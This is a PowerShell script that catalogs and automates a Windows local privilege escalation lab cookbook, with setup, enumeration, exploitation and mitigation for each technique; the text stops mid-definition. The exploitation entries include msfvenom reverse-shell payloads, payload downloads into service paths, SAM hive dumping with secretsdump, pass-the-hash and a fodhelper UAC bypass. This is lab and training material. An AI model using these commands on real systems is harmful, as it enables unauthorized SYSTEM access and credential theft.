<# 
.SYNOPSIS
    Import/verify/plan the Windows Local Privilege Escalation Cookbook.

.DESCRIPTION
    Reads the nickvourd/Windows-Local-Privilege-Escalation-Cookbook repository,
    extracts technique notes, lab setup scripts, source files, binaries, images,
    checksums, and known issues, and generates machine-readable plus human-readable
    inventories and a safe PowerShell runbook.

    Commands:
      import     Generate cookbook-playbooks.json/.md, cookbook-resources.json/.md,
                 cookbook-runbook.ps1, and Cookbook-Report.md
      list       Show techniques
      resources  Show file/checksum/resource inventory and issues
      verify     Verify checksums, PowerShell syntax, JSON, and required files
      plan       Generate cookbook-runbook.ps1
      run        Execute cookbook-runbook.ps1 (dry-run unless -Execute -Yes)

    Safety:
      * import/list/resources/verify never execute lab setup or exploit commands.
      * run is dry-run by default; -Execute -Yes is required.
      * Setup scripts that restart the computer are skipped unless -AllowRestart.
      * Exploitation commands require -Exploit in addition to -Execute -Yes.
      * The upstream StoredCredentialsRunas.ps1 is broken (*** placeholder);
        the fixed copy in fixed/ is used when available.

.PARAMETER Root
    Cookbook repository root. Defaults to the sibling
    Windows-Local-Privilege-Escalation-Cookbook directory.

.PARAMETER Out
    Output directory for generated artifacts. Defaults to this script's directory.

.PARAMETER Action
    import | list | resources | verify | plan | run

.PARAMETER Technique
    Technique id/name filter for run/plan.

.PARAMETER Filter
    Regex filter for technique name/id or resource path.

.PARAMETER Execute
    Actually execute the runbook/setup/enumeration commands.

.PARAMETER Yes
    Skip confirmation prompts when -Execute is used.

.PARAMETER AllowRestart
    Allow setup scripts that restart the computer to run.

.PARAMETER Exploit
    Allow exploitation commands when -Execute -Yes is used.

.PARAMETER Strict
    verify exits nonzero on any issue (useful for CI).

.EXAMPLE
    pwsh -File ./Cookbook-Automation.ps1 -Action import

.EXAMPLE
    pwsh -File ./Cookbook-Automation.ps1 -Action list

.EXAMPLE
    pwsh -File ./Cookbook-Automation.ps1 -Action resources

.EXAMPLE
    pwsh -File ./Cookbook-Automation.ps1 -Action verify -Strict

.EXAMPLE
    pwsh -File ./Cookbook-Automation.ps1 -Action run -Execute -Yes -AllowRestart
#>
[CmdletBinding()]
param(
    [ValidateSet('import', 'list', 'resources', 'verify', 'plan', 'run')]
    [string]$Action = 'import',
    [string]$Root = '',
    [string]$Out = '',
    [string]$Technique = '',
    [string]$Filter = '',
    [switch]$Execute,
    [switch]$Yes,
    [switch]$AllowRestart,
    [switch]$Exploit,
    [switch]$Strict
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

function Resolve-CookbookRoot {
    param([string]$Suggested)
    if ($Suggested) {
        if (-not (Test-Path -LiteralPath $Suggested -PathType Container)) {
            throw "Cookbook root not found: $Suggested"
        }
        return (Resolve-Path -LiteralPath $Suggested).Path
    }

    $candidates = @(
        (Join-Path (Split-Path -Parent (Split-Path -Parent $PSScriptRoot)) 'cookbook'),
        (Join-Path $PSScriptRoot '..' '..' '..' 'Windows-Local-Privilege-Escalation-Cookbook'),
        (Join-Path (Split-Path -Path (Split-Path -Path $PSScriptRoot -Parent) -Parent) 'Windows-Local-Privilege-Escalation-Cookbook'),
        (Join-Path $PSScriptRoot 'Windows-Local-Privilege-Escalation-Cookbook'),
        (Join-Path $PSScriptRoot '..' 'Windows-Local-Privilege-Escalation-Cookbook'),
        (Join-Path $PSScriptRoot '..' '..' 'Windows-Local-Privilege-Escalation-Cookbook')
    )
    foreach ($c in $candidates) {
        if (Test-Path -LiteralPath (Join-Path $c 'README.md')) {
            return (Resolve-Path -LiteralPath $c).Path
        }
    }
    throw 'Could not locate Windows-Local-Privilege-Escalation-Cookbook. Use -Root.'
}

function Resolve-OutDir {
    param([string]$Suggested)
    if ($Suggested) {
        if (-not (Test-Path -LiteralPath $Suggested)) {
            New-Item -ItemType Directory -Path $Suggested -Force | Out-Null
        }
        return (Resolve-Path -LiteralPath $Suggested).Path
    }
    $defaultCookbook = Join-Path (Split-Path -Parent (Split-Path -Parent $PSScriptRoot)) 'cookbook'
    if (Test-Path -LiteralPath (Join-Path $defaultCookbook 'README.md')) {
        return (Resolve-Path -LiteralPath $defaultCookbook).Path
    }
    if (-not (Test-Path -LiteralPath $PSScriptRoot)) {
        New-Item -ItemType Directory -Path $PSScriptRoot -Force | Out-Null
    }
    return (Resolve-Path -LiteralPath $PSScriptRoot).Path
}

function Get-PropValue {
    param($Object, [string]$Name, $Default)
    if ($null -ne $Object -and $Object.PSObject.Properties.Name -contains $Name) { return $Object.$Name }
    return $Default
}

function Get-PropValue {
    param($Object, [string]$Name, $Default)
    if ($null -ne $Object -and $Object.PSObject.Properties.Name -contains $Name) { return $Object.$Name }
    return $Default
}

function Get-SectionText {
    param([string]$Text, [string]$Heading)
    $pattern = "(?s)## $Heading\s*(.*?)(?=\n## )"
    $m = [regex]::Match($Text, $pattern)
    if ($m.Success) { return $m.Groups[1].Value.Trim() }
    return ''
}

function Get-CodeBlocks {
    param([string]$Text)
    $blocks = New-Object System.Collections.ArrayList
    $in = $false
    $sb = New-Object System.Text.StringBuilder
    foreach ($line in ($Text -split "\r?\n")) {
        if ($line -match '^\s*```') {
            if (-not $in) {
                $in = $true
                [void]$sb.Clear()
            }
            else {
                $in = $false
                $value = $sb.ToString().Trim()
                if ($value) { [void]$blocks.Add($value) }
            }
        }
        elseif ($in) {
            [void]$sb.AppendLine($line)
        }
    }
    return @($blocks)
}

function Get-MarkdownLinks {
    param([string]$Text)
    return @([regex]::Matches($Text, '\[[^\]]*\]\(([^)]+)\)') | ForEach-Object { $_.Groups[1].Value })
}

function Get-LocalLinks {
    param([string]$Text, [string]$Prefix)
    $result = New-Object System.Collections.ArrayList
    foreach ($u in (Get-MarkdownLinks -Text $Text)) {
        if ($u -like "$Prefix*") {
            $p = $u.Substring($Prefix.Length)
            if ($p -and -not $p.Contains('?')) { [void]$result.Add($p) }
        }
    }
    return @($result)
}

function Get-References {
    param([string]$Text)
    $section = Get-SectionText -Text $Text -Heading 'References'
    $refs = New-Object System.Collections.ArrayList
    foreach ($line in ($section -split "\r?\n")) {
        if ($line -match '^\s*[-*]\s+\[([^\]]+)\]\(([^)]+)\)') {
            [void]$refs.Add([pscustomobject]@{ title = $Matches[1]; url = $Matches[2] })
        }
    }
    return @($refs)
}

function Get-ChecksumRecords {
    param([string]$Path)
    $records = New-Object System.Collections.ArrayList
    if (-not (Test-Path -LiteralPath $Path)) { return @($records) }
    foreach ($line in (Get-Content -LiteralPath $Path)) {
        $line = $line.Trim()
        if (-not $line -or $line -match '^#') { continue }
        $m = [regex]::Match($line, '^(?<file>.+?)\s+(?<md5>[0-9a-fA-F]{32})$')
        if ($m.Success) {
            [void]$records.Add([pscustomobject]@{ file = $m.Groups['file'].Value.Trim(); md5 = $m.Groups['md5'].Value.ToLowerInvariant() })
        }
    }
    return @($records)
}

function Resolve-BinaryChecksum {
    <#
    .SYNOPSIS
        Resolve and verify binary checksum with deterministic precedence.
    .DESCRIPTION
        Checks expected hashes in order: (1) checksums.json (SHA-256), (2) Checksum-Binaries.txt (MD5), (3) local lock file.
        If Strict and no expected hash found, records local SHA-256 without failing unless -AllowUnpinnedHash is set.
    #>
    param(
        [Parameter(Mandatory)][string]$FilePath,
        [hashtable]$ExpectedSha256 = @{},
        [hashtable]$ExpectedMd5 = @{},
        [switch]$Strict,
        [switch]$AllowUnpinnedHash
    )
    if (-not (Test-Path -LiteralPath $FilePath -PathType Leaf)) {
        throw "Binary missing: $FilePath"
    }
    $actualSha256 = (Get-FileHash -LiteralPath $FilePath -Algorithm SHA256).Hash.ToLowerInvariant()
    $actualMd5 = (Get-FileHash -LiteralPath $FilePath -Algorithm MD5).Hash.ToLowerInvariant()
    $fileName = [System.IO.Path]::GetFileName($FilePath)

    # 1. Check explicit SHA-256 manifest
    $keySha = $ExpectedSha256.Keys | Where-Object { $_ -ieq $fileName -or $_ -ieq $FilePath } | Select-Object -First 1
    if ($keySha) {
        $expected = ([string]$ExpectedSha256[$keySha]).Trim().ToLowerInvariant()
        if ($actualSha256 -ne $expected) {
            throw "SHA-256 mismatch for $fileName (expected $expected, got $actualSha256)"
        }
        return [PSCustomObject]@{ Status = 'VerifiedSha256'; Sha256 = $actualSha256; Md5 = $actualMd5 }
    }

    # 2. Check MD5 manifest (legacy)
    $keyMd5 = $ExpectedMd5.Keys | Where-Object { $_ -ieq $fileName -or $_ -ieq $FilePath } | Select-Object -First 1
    if ($keyMd5) {
        $expected = ([string]$ExpectedMd5[$keyMd5]).Trim().ToLowerInvariant()
        if ($actualMd5 -ne $expected) {
            throw "MD5 mismatch for $fileName (expected $expected, got $actualMd5)"
        }
        return [PSCustomObject]@{ Status = 'VerifiedMd5'; Sha256 = $actualSha256; Md5 = $actualMd5 }
    }

    # 3. No expected hash
    if ($Strict -and -not $AllowUnpinnedHash) {
        Write-Warning "No pinned expected hash found for '$fileName'; recorded local SHA-256 ($actualSha256) without external mismatch."
    }
    return [PSCustomObject]@{ Status = 'LocalHashRecorded'; Sha256 = $actualSha256; Md5 = $actualMd5 }
}

function Get-TechniqueMetadata {
    # Keyed by note file stem. Commands use LHOST/LPORT/IP/USER/PASS placeholders.
    return @{
        'AlwaysInstallElevated' = @{
            id = 'always-install-elevated'
            name = 'AlwaysInstallElevated'
            category = 'Configuration / Windows Installer'
            severity = 'High'
            privilege = 'Administrator (via elevated MSI)'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/AlwaysInstallElevated.ps1'
            setup = @(
                'gpedit.msc: Computer Configuration > Administrative Templates > Windows Components > Windows Installer > Always install with elevated privileges = Enabled',
                'gpedit.msc: User Configuration > Administrative Templates > Windows Components > Windows Installer > Always install with elevated privileges = Enabled',
                'gpupdate /force'
            )
            enumeration = @(
                'reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated',
                'reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated',
                'SharpUp.exe audit AlwaysInstallElevated'
            )
            exploitation = @(
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f msi > payload.msi',
                'msiexec /quiet /qn /i payload.msi',
                'msiexec /q /n /uninstall payload.msi'
            )
            mitigation = 'Set AlwaysInstallElevated=0 in HKLM and HKCU; remove unauthorized MSIs; audit Windows Installer policy.'
        }
        'AnswerFiles' = @{
            id = 'answer-files'
            name = 'Answer files (Unattend files)'
            category = 'Credential / Unattended installation'
            severity = 'High'
            privilege = 'Administrator / cached credentials'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/AnswerFiles.ps1'
            setup = @(
                'Enable-LocalUser -Name Administrator (or run fixed/EnableLocalAdmin.ps1 -NoRestart)',
                'New-Item -Path C:\Windows\Panther\Unattend -ItemType Directory -Force',
                'Copy Lab-Setup-Source-Code\unattend.xml to C:\Windows\Panther\Unattend\unattend.xml'
            )
            enumeration = @(
                "Get-ChildItem 'C:\Windows\Panther\unattend.xml','C:\Windows\Panther\Unattend\unattend.xml','C:\Windows\System32\Sysprep\unattend.xml','C:\Windows\System32\Sysprep\sysprep.xml','C:\Windows\System32\Sysprep\Panther\unattend.xml','C:\Windows\sysprep.inf','C:\Windows\unattend.xml','C:\unattend.xml','C:\sysprep.inf' -ErrorAction SilentlyContinue",
                'SharpUp.exe audit UnattendedInstallFiles'
            )
            exploitation = @(
                "type C:\Windows\Panther\Unattend\unattend.xml",
                "echo '<base64>' | base64 -d",
                "nxc smb <ip> -u <user> -p '<password>' -x whoami"
            )
            mitigation = 'Use strong encryption or remove password fields; restrict access to unattend/Sysprep files; audit for embedded credentials.'
        }
        'LeakedCredentialsGitHubRepository' = @{
            id = 'leaked-credentials-github'
            name = 'Leaked Credentials (GitHub Repository)'
            category = 'Credential / Source control'
            severity = 'High'
            privilege = 'Low-privileged user / repository access'
            requiresAdmin = $false
            restart = $false
            documented = $true
            setupScript = ''
            setup = @(
                'Install Git',
                'git clone https://github.com/nickvourd/Demo-App.git'
            )
            enumeration = @(
                'git log',
                'git diff <commit-id-1> <commit-id-2>',
                'git show'
            )
            exploitation = @(
                "nxc smb <ip> -u <user> -p '<password>' -x whoami"
            )
            mitigation = 'Rewrite history with git filter-repo, add .gitignore for secrets, and rotate leaked credentials immediately.'
        }
        'LeakedCredentialsHardcodedCredentials' = @{
            id = 'leaked-credentials-hardcoded'
            name = 'Leaked Credentials (Hardcoded Credentials)'
            category = 'Credential / Application source'
            severity = 'High'
            privilege = 'Low-privileged user / source access'
            requiresAdmin = $false
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/HardcodedCredentialsDotNetApp.ps1'
            setup = @(
                'Run fixed/EnableLocalAdmin.ps1 -NoRestart if local Administrator must be enabled',
                'Run Lab-Setup-Scripts/HardcodedCredentialsDotNetApp.ps1 (or HardcodedCredentialsJavaApp.ps1 with Java installed)',
                'Place CustomDotNetApp.exe in C:\Program Files\CustomDotNetApp\ or CustomJavaApp.jar in C:\Program Files\CustomJavaApp\'
            )
            enumeration = @(
                'Locate C:\Program Files\CustomDotNetApp\CustomDotNetApp.exe or C:\Program Files\CustomJavaApp\CustomJavaApp.jar',
                'Open the .exe in dnSpy and inspect CustomDotNetApp.Service1.Authenticate',
                'Open the .jar/class in JD-GUI and inspect CustomJavaApp.authenticate'
            )
            exploitation = @(
                "nxc smb <ip> -u <user> -p '<password>' -x whoami"
            )
            mitigation = 'Remove hardcoded credentials; use a secret store/encryption; obfuscate/pack where appropriate; rotate credentials.'
        }
        'LeakedCredentialsPowerShellHistory' = @{
            id = 'leaked-credentials-powershell-history'
            name = 'Leaked Credentials (PowerShell History)'
            category = 'Credential / Command history'
            severity = 'High'
            privilege = 'User / read access to profile'
            requiresAdmin = $false
            restart = $false
            documented = $true
            setupScript = ''
            setup = @(
                'Run fixed/EnableLocalAdmin.ps1 -NoRestart if local Administrator must be enabled',
                "net user Administrator Passw0rd!"
            )
            enumeration = @(
                "Get-Content C:\Users\<User>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
            )
            exploitation = @(
                'Use the recovered credential for RDP/WinRM/SMB; for example: mstsc /v:<ip> /u:<user>'
            )
            mitigation = 'Clear PSReadLine history, disable/deprecate persistent history where possible, and rotate exposed credentials.'
        }
        'LogonAutostartExecutionRegistryRunKeys' = @{
            id = 'logon-autostart-registry-run-keys'
            name = 'Logon Autostart Execution (Registry Run Keys)'
            category = 'Persistence / Autostart'
            severity = 'High'
            privilege = 'Administrator (setup) / user (execution)'
            requiresAdmin = $true
            restart = $true
            documented = $true
            setupScript = 'Lab-Setup-Scripts/LogonAutostartExecutionRegistryRunKeys.ps1'
            setup = @(
                'Create C:\Program Files\NickvourdSrv',
                'Copy Lab-Setup-Binary\NCV_ADM64.exe into the folder',
                'Grant BUILTIN\Users FullControl on the folder',
                'Create HKLM\Software\Microsoft\Windows\CurrentVersion\Run\NickvourdSrv = C:\Program Files\NickvourdSrv\NCV_AMD64.exe'
            )
            enumeration = @(
                'reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run',
                'SharpUp.exe audit RegistryAutoruns'
            )
            exploitation = @(
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > shell.exe',
                'Copy shell.exe to C:\Program Files\NickvourdSrv\NCV_AMD64.exe (back up the original first)',
                'Reboot and log in; verify the reverse shell'
            )
            mitigation = 'Restrict write permissions on autostart folders/keys; remove rogue Run values; monitor Run/RunOnce keys.'
        }
        'LogonAutostartExecutionStartupFolder' = @{
            id = 'logon-autostart-startup-folder'
            name = 'Logon Autostart Execution (Startup Folder)'
            category = 'Persistence / Autostart'
            severity = 'High'
            privilege = 'Administrator (setup) / user (execution)'
            requiresAdmin = $true
            restart = $true
            documented = $true
            setupScript = 'Lab-Setup-Scripts/LogonAutostartExecutionStartupFolder.ps1'
            setup = @(
                'Grant BUILTIN\Users FullControl on C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup'
            )
            enumeration = @(
                'icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"',
                'accesschk.exe /accepteula "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"'
            )
            exploitation = @(
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > shell.exe',
                'Copy shell.exe to C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup',
                'Reboot and log in; verify the reverse shell'
            )
            mitigation = 'Restrict write permissions on the Startup folder; restore defaults with takeown/icacls; monitor Startup.'
        }
        'SeBackupPrivilege' = @{
            id = 'sebackup-privilege'
            name = 'SeBackupPrivilege'
            category = 'Privilege / Backup'
            severity = 'High'
            privilege = 'SeBackupPrivilege / SYSTEM-adjacent file access'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/SeBackupPrivilege.ps1'
            setup = @(
                'Run fixed/EnableLocalAdmin.ps1 -NoRestart if local Administrator must be enabled',
                'Run Lab-Setup-Scripts/SeBackupPrivilege.ps1 (creates ncv/Passw0rd!, enables WinRM, grants SeBackupPrivilege)'
            )
            enumeration = @(
                'whoami /priv',
                'SharpUp.exe audit TokenPrivileges'
            )
            exploitation = @(
                'mkdir C:\temp',
                'reg save hklm\sam C:\temp\sam.hive',
                'reg save hklm\system C:\temp\system.hive',
                'impacket-secretsdump -sam C:\temp\sam.hive -system C:\temp\system.hive LOCAL',
                'evil-winrm -i <ip> -u Administrator -H <hash>'
            )
            mitigation = 'Remove SeBackupPrivilege from User Rights Assignment; apply least privilege; audit backup privilege use.'
        }
        'SeImpersonatePrivilege' = @{
            id = 'seimpersonate-privilege'
            name = 'SeImpersonatePrivilege'
            category = 'Privilege / Impersonation'
            severity = 'High'
            privilege = 'SeImpersonatePrivilege / IIS AppPool identity'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/SeImpersonatePrivilege.ps1'
            setup = @(
                'Use Windows Server 2019 (build 17763) or equivalent',
                'Run Lab-Setup-Scripts/SeImpersonatePrivilege.ps1 (installs IIS/ASP.NET/WCF, deploys index.html and cmdasp.aspx)',
                'Access the web application as iis apppool\defaultapppool'
            )
            enumeration = @(
                'whoami /priv',
                'SharpUp.exe audit TokenPrivileges'
            )
            exploitation = @(
                'PrintSpoofer64.exe -i -c cmd'
            )
            mitigation = 'Remove SeImpersonatePrivilege from User Rights Assignment; secure web apps/IIS; patch impersonation abuse.'
        }
        'StoredCredentialsRunas' = @{
            id = 'stored-credentials-runas'
            name = 'Stored Credentials (Runas)'
            category = 'Credential / Credential Manager'
            severity = 'High'
            privilege = 'Stored domain/local credentials'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/StoredCredentialsRunas.ps1'
            fixedScript = 'fixed/StoredCredentialsRunas.ps1'
            setup = @(
                'Run fixed/EnableLocalAdmin.ps1 -NoRestart if local Administrator must be enabled',
                'Run fixed/StoredCredentialsRunas.ps1 (prompts for the password; the upstream script has a broken *** placeholder)'
            )
            enumeration = @(
                'cmdkey /list'
            )
            exploitation = @(
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > nikos.exe',
                'runas /savecred /user:WORKGROUP\Administrator "C:\Windows\Tasks\nikos.exe"'
            )
            mitigation = 'Remove stored credentials; avoid runas /savecred; rotate credentials; monitor Credential Manager access.'
        }
        'UACBypass' = @{
            id = 'uac-bypass'
            name = 'UAC Bypass'
            category = 'UAC / Bypass'
            severity = 'High'
            privilege = 'Medium-integrity user'
            requiresAdmin = $true
            restart = $true
            documented = $true
            setupScript = 'Lab-Setup-Scripts/EnableUAC.ps1'
            setup = @(
                'Run Lab-Setup-Scripts/EnableUAC.ps1 (sets EnableLUA=1 and restarts)'
            )
            enumeration = @(
                'reg query HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA',
                'SharpUp.exe audit'
            )
            exploitation = @(
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > nikos.exe',
                'New-Item -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Force',
                'New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Name "DelegateExecute" -Value "" -Force',
                'Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Name "(default)" -Value "powershell -exec bypass -c C:\<full_path>\<binary.exe>" -Force',
                'C:\Windows\System32\fodhelper.exe'
            )
            mitigation = 'Use Prompt for credentials for UAC; keep systems patched; monitor HKCU\Software\Classes\ms-settings and fodhelper execution.'
        }
        'UnquotedServicePath' = @{
            id = 'unquoted-service-path'
            name = 'Unquoted Service Path'
            category = 'Service / Path'
            severity = 'High'
            privilege = 'Local SYSTEM (via service restart)'
            requiresAdmin = $true
            restart = $true
            documented = $true
            setupScript = 'Lab-Setup-Scripts/UnquotedServicePath.ps1'
            fixedScript = 'fixed/UnquotedServicePath.ps1'
            setup = @(
                'Run fixed/UnquotedServicePath.ps1 (creates C:\Program Files\Vulnerable Service1, copies Service 1.exe, grants BUILTIN\Users write, installs the service, sets the DACL)'
            )
            enumeration = @(
                            'wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows\"',
                            'sc qc "Vulnerable Service 1"',
                            'icacls "C:\Program Files\Vulnerable Service1"',
                            'SharpUp.exe audit UnquotedServicePath'
                        )
            exploitation = @(
                'sc query "Vulnerable Service 1"',
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > Service.exe',
                'iwr -Uri http://<ip>:<port>/Service.exe -Outfile "C:\Program Files\Vulnerable Service1\Service.exe"',
                'sc stop "Vulnerable Service 1"',
                'sc start "Vulnerable Service 1"'
            )
            mitigation = 'Quote service binary paths; restrict write permissions on service directories/binaries; audit unquoted service paths.'
        }
        'WeakRegistryPermissions' = @{
            id = 'weak-registry-permissions'
            name = 'Weak Registry Permissions'
            category = 'Service / Registry ACL'
            severity = 'High'
            privilege = 'Local SYSTEM (via service ImagePath change)'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/WeakRegistryPermissions.ps1'
            setup = @(
                'Run Lab-Setup-Scripts/WeakRegistryPermissions.ps1 (creates C:\Program Files\CustomSrv4, copies Service4.exe, installs the service, grants BUILTIN\Users FullControl on the service registry key)'
            )
            enumeration = @(
                'Get-Acl -Path "HKLM:\SYSTEM\CurrentControlSet\Services\Vulnerable Service 4" | fl',
                'reg query "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Vulnerable Service 4"',
                'SharpUp.exe audit ModifiableServiceRegistryKeys'
            )
            exploitation = @(
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > Service4.exe',
                'iwr -Uri http://<ip>:<port>/Service4.exe -Outfile C:\Windows\Tasks\Service4.exe',
                'reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Vulnerable Service 4" /t REG_EXPAND_SZ /v ImagePath /d "C:\Windows\Tasks\Service4.exe" /f',
                'sc start "Vulnerable Service 4"'
            )
            mitigation = 'Remove Users FullControl from service registry keys; use deny ACEs where appropriate; audit service registry ACLs.'
        }
        'WeakServiceBinaryPermissions' = @{
            id = 'weak-service-binary-permissions'
            name = 'Weak Service Binary Permissions'
            category = 'Service / Binary ACL'
            severity = 'High'
            privilege = 'Local SYSTEM (via service binary overwrite)'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/WeakServiceBinaryPermissions.ps1'
            setup = @(
                'Run Lab-Setup-Scripts/WeakServiceBinaryPermissions.ps1 (creates C:\Program Files\CustomSrv2, copies Service2.exe, grants BUILTIN\Users Modify on the exe, installs the service, sets the DACL)'
            )
            enumeration = @(
                'icacls "C:\Program Files\CustomSrv2\Service2.exe"',
                'sc qc "Vulnerable Service 2"',
                'sc query "Vulnerable Service 2"',
                'SharpUp.exe audit ModifiableServiceBinaries'
            )
            exploitation = @(
                'sc stop "Vulnerable Service 2"',
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > Service2.exe',
                'iwr -Uri http://<ip>:<port>/Service2.exe -Outfile C:\Program Files\CustomSrv2\Service2.exe',
                'sc start "Vulnerable Service 2"'
            )
            mitigation = 'Remove BUILTIN\Users modify permission from service binaries; icacls /remove:g; audit binary ACLs.'
        }
        'WeakServicePermissions' = @{
            id = 'weak-service-permissions'
            name = 'Weak Service Permissions'
            category = 'Service / DACL'
            severity = 'High'
            privilege = 'Local SYSTEM (via service binary path change)'
            requiresAdmin = $true
            restart = $false
            documented = $true
            setupScript = 'Lab-Setup-Scripts/WeakServicePermissions.ps1'
            setup = @(
                'Run Lab-Setup-Scripts/WeakServicePermissions.ps1 (creates C:\Program Files\CustomSrv3, copies Service3.exe, installs the service, grants BUILTIN\Users write-DAC via the service SDDL)'
            )
            enumeration = @(
                'SharpUp.exe audit ModifiableServices',
                'sc qc "Vulnerable Service 3"'
            )
            exploitation = @(
                'msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > nikos.exe',
                'mkdir C:\TempFolder',
                'iwr -Uri http://<ip>:<port>/nikos.exe -Outfile C:\TempFolder\nikos.exe',
                'sc config "Vulnerable Service 3" binPath= C:\TempFolder\nikos.exe',
                'sc qc "Vulnerable Service 3"',
                'sc stop "Vulnerable Service 3"',
                'sc start "Vulnerable Service 3"'
            )
            mitigation = 'Reset service DACLs to the default System/Admin/AU/SU ACEs; audit service permissions; avoid writable service configuration.'
        }
    }
}

function Get-Techniques {
    param([string]$Root)

    $readme = Get-Content -LiteralPath (Join-Path $Root 'README.md') -Raw
    $links = @([regex]::Matches($readme, '\[[^\]]*\]\(/Notes/([^)]+\.md)\)') | ForEach-Object { $_.Groups[1].Value })
    $meta = Get-TechniqueMetadata
    $techniques = New-Object System.Collections.ArrayList

    foreach ($link in $links) {
        $stem = [System.IO.Path]::GetFileNameWithoutExtension($link)
        $notePath = Join-Path $Root ('Notes/' + $stem + '.md')
        if (-not (Test-Path -LiteralPath $notePath)) { continue }
        $text = Get-Content -LiteralPath $notePath -Raw
        $m = $meta[$stem]
        if (-not $m) {
            $m = @{
                id = ($stem.ToLowerInvariant() -replace '[^a-z0-9]+', '-')
                name = $stem
                category = 'Unclassified'
                severity = 'Unknown'
                privilege = ''
                requiresAdmin = $false
                restart = $false
                documented = $true
                setupScript = ''
                setup = @()
                enumeration = @()
                exploitation = @()
                mitigation = ''
            }
        }

        $setupScript = ''
        if ($m.PSObject.Properties['setupScript']) { $setupScript = $m.setupScript }
        $fixedScript = ''
        if ($m.PSObject.Properties['fixedScript']) { $fixedScript = $m.fixedScript }

        $technique = [pscustomobject]@{
            id = $m.id
            name = $m.name
            category = $m.category
            severity = $m.severity
            privilege = $m.privilege
            requiresAdmin = [bool]$m.requiresAdmin
            restartRequired = [bool]$m.restart
            documented = [bool]$m.documented
            note = "Notes/$stem.md"
            description = (Get-SectionText -Text $text -Heading 'Description')
            setupScript = $setupScript
            fixedScript = $fixedScript
            setup = @($m.setup)
            enumeration = @($m.enumeration)
            exploitation = @($m.exploitation)
            mitigation = $m.mitigation
            references = @(Get-References -Text $text)
            noteCodeBlocks = @(Get-CodeBlocks -Text $text)
            sourceRoot = $Root
        }
        [void]$techniques.Add($technique)
    }

    # Additional script not linked from the README: StoredCredentialsWinlogon.
    $winlogonScript = 'Lab-Setup-Scripts/StoredCredentialsWinlogon.ps1'
    if (Test-Path -LiteralPath (Join-Path $Root $winlogonScript)) {
        [void]$techniques.Add([pscustomobject]@{
            id = 'stored-credentials-winlogon'
            name = 'Stored Credentials (Winlogon) [additional script]'
            category = 'Credential / AutoLogon'
            severity = 'High'
            privilege = 'Stored auto-logon credentials'
            requiresAdmin = $true
            restartRequired = $true
            documented = $false
            note = ''
            description = 'Not documented in the README. The script configures Winlogon AutoAdminLogon with DefaultUserName/DefaultPassword/DefaultDomainName and restarts the host.'
            setupScript = $winlogonScript
            fixedScript = 'fixed/StoredCredentialsWinlogon.ps1'
            setup = @(
                'Run fixed/StoredCredentialsWinlogon.ps1 (prompts for password; use -NoRestart to avoid reboot)'
            )
            enumeration = @(
                'reg query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon /v AutoAdminLogon',
                'reg query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon /v DefaultUserName',
                'reg query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon /v DefaultDomainName'
            )
            exploitation = @(
                'Read DefaultPassword from the Winlogon key (or rely on the auto-logon session) and use the credentials'
            )
            mitigation = 'Remove AutoAdminLogon/DefaultPassword/DefaultUserName; use LAPS or a privileged access workstation; audit auto-logon configuration.'
            references = @()
            noteCodeBlocks = @(Get-CodeBlocks -Text (Get-Content -LiteralPath (Join-Path $Root $winlogonScript) -Raw))
            sourceRoot = $Root
        })
    }

    # Image-only asset: DllHijacking screenshots exist but there is no note/script.
    $dllImages = @(
        'Pictures/Dll-Hijacking-Manual-Setup.png',
        'Pictures/Dll-Hijacking-Manual-Setup-2.png'
    ) | Where-Object { Test-Path -LiteralPath (Join-Path $Root $_) }
    if ($dllImages.Count -gt 0) {
        [void]$techniques.Add([pscustomobject]@{
            id = 'dll-hijacking'
            name = 'DLL Hijacking [image-only / incomplete]'
            category = 'Persistence / DLL hijacking'
            severity = 'High'
            privilege = 'Unknown (manual review required)'
            requiresAdmin = $false
            restartRequired = $false
            documented = $false
            note = ''
